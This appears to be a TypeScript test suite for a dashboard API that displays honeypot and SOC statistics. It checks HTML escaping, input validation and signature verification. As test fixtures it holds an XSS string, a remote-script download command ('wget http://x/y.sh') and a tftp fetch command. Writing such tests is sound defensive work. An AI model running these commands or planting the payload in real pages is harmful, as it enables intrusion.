import { strict as assert } from "node:assert";
import { generateKeyPairSync, sign } from "node:crypto";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { POST as honeypotPost } from "../src/app/api/honeypot-stats/route";
import { POST as socPost } from "../src/app/api/soc-stats/route";
import { TopList } from "../src/components/honeypot/top-list";
import {
	type HoneypotStats,
	parseHoneypotStats,
} from "../src/lib/honeypot-stats";
import { openHoneypotEnvelope } from "../src/lib/honeypot-store";
import { openEnvelope } from "../src/lib/soc-stats";

const { publicKey, privateKey } = generateKeyPairSync("ed25519");
process.env.SOC_STATS_PUBLIC_KEY = publicKey
	.export({ type: "spki", format: "pem" })
	.toString();

const envelope = (payload: unknown) => {
	const data = Buffer.from(JSON.stringify(payload));
	return {
		payload: data.toString("base64"),
		sig: sign(null, data, privateKey).toString("base64"),
	};
};

const recent = new Date(Date.now() - 10 * 60 * 1000)
	.toISOString()
	.replace(/\.\d+Z$/, "Z");

const totals = {
	connections: 900,
	login_failed: 700,
	login_success: 150,
	commands: 420,
	downloads: 12,
	unique_ips: 85,
};

const honeypot = (): HoneypotStats => ({
	v: 1,
	kind: "honeypot",
	generated_at: recent,
	totals: { h24: totals, d7: { ...totals, connections: 6000 } },
	protocols_7d: { ssh: 4000, telnet: 2000 },
	hourly_24h: Array.from({ length: 24 }, (_, i) => 20 + i),
	daily_30d: [
		{ date: "2026-12-01", connections: 800, unique_ips: 70 },
		{ date: "2026-12-02", connections: 950, unique_ips: 90 },
	],
	funnel_7d: {
		connected: 6000,
		logged_in: 900,
		ran_commands: 400,
		tried_download: 40,
	},
	top_usernames_7d: [{ value: "root", count: 500 }],
	top_passwords_7d: [{ value: "<script>alert(1)</script>", count: 3 }],
	top_commands_7d: [{ value: "/bin/busybox HISILICON", count: 90 }],
	mitre_7d: [
		{ id: "T1110", count: 700 },
		{ id: "T1082", count: 40 },
	],
});

const socV1 = {
	v: 1,
	generated_at: recent,
	agents_active: 4,
	alerts: {
		h24: { low: 1, medium: 2, high: 0 },
		d7: { low: 10, medium: 5, high: 1 },
	},
	tactics_7d: [],
	vulnerabilities: { critical: 1, high: 2, medium: 3, low: 4 },
};

const post = (handler: (req: Request) => Promise<Response>, body: unknown) => {
	const raw = JSON.stringify(body);
	return handler(
		new Request("http://localhost/api", {
			method: "POST",
			headers: {
				"content-type": "application/json",
				"content-length": String(Buffer.byteLength(raw)),
			},
			body: raw,
		}),
	);
};

const cases: [string, () => void | Promise<void>][] = [
	[
		"attacker text renders as escaped plain text",
		() => {
			const html = renderToStaticMarkup(
				createElement(TopList, {
					title: "passwords",
					entries: honeypot().top_passwords_7d,
					empty: "",
					expand: "",
				}),
			);
			assert.ok(!html.includes("<script>"));
			assert.ok(html.includes("&lt;script&gt;alert(1)&lt;/script&gt;"));
			assert.ok(!html.includes("<a "));
		},
	],
	[
		"valid honeypot payload accepted",
		() => assert.ok(parseHoneypotStats(honeypot())),
	],
	[
		"valid honeypot envelope opens",
		() =>
			assert.equal(
				openHoneypotEnvelope(envelope(honeypot()))?.stats.kind,
				"honeypot",
			),
	],
	[
		"wrong kind rejected",
		() =>
			assert.equal(parseHoneypotStats({ ...honeypot(), kind: "soc" }), null),
	],
	[
		"command with URL rejected",
		() =>
			assert.equal(
				parseHoneypotStats({
					...honeypot(),
					top_commands_7d: [{ value: "wget http://x/y.sh", count: 1 }],
				}),
				null,
			),
	],
	[
		"command with IP rejected",
		() =>
			assert.equal(
				parseHoneypotStats({
					...honeypot(),
					top_commands_7d: [{ value: "tftp 203.0.113.5", count: 1 }],
				}),
				null,
			),
	],
	[
		"control character rejected",
		() =>
			assert.equal(
				parseHoneypotStats({
					...honeypot(),
					top_usernames_7d: [{ value: "ro\u001bot", count: 1 }],
				}),
				null,
			),
	],
	[
		"funnel logged_in > connected rejected",
		() =>
			assert.equal(
				parseHoneypotStats({
					...honeypot(),
					funnel_7d: {
						connected: 10,
						logged_in: 11,
						ran_commands: 0,
						tried_download: 0,
					},
				}),
				null,
			),
	],
	[
		"SOC envelope rejected by honeypot parser",
		() => assert.equal(openHoneypotEnvelope(envelope(socV1)), null),
	],
	[
		"honeypot envelope rejected by SOC parser",
		() => assert.equal(openEnvelope(envelope(honeypot())), null),
	],
	[
		"SOC payload with kind rejected by SOC parser",
		() => assert.equal(openEnvelope(envelope({ ...socV1, kind: "soc" })), null),
	],
	[
		"/api/soc-stats answers 401 to a signed honeypot payload",
		async () =>
			assert.equal((await post(socPost, envelope(honeypot()))).status, 401),
	],
	[
		"/api/honeypot-stats answers 401 to a signed SOC payload",
		async () =>
			assert.equal((await post(honeypotPost, envelope(socV1))).status, 401),
	],
	[
		"/api/honeypot-stats answers 401 to a forged signature",
		async () => {
			const e = envelope(honeypot());
			assert.equal(
				(
					await post(honeypotPost, {
						...e,
						payload: envelope({ ...honeypot(), mitre_7d: [] }).payload,
					})
				).status,
				401,
			);
		},
	],
];

const log = (line: string) => process.stdout.write(`${line}\n`);

let failed = 0;
for (const [name, run] of cases) {
	try {
		await run();
		log(`ok   ${name}`);
	} catch (error) {
		failed++;
		log(`FAIL ${name}`);
		log(String(error));
	}
}
log(`${cases.length - failed}/${cases.length} passed`);
if (failed > 0) process.exit(1);
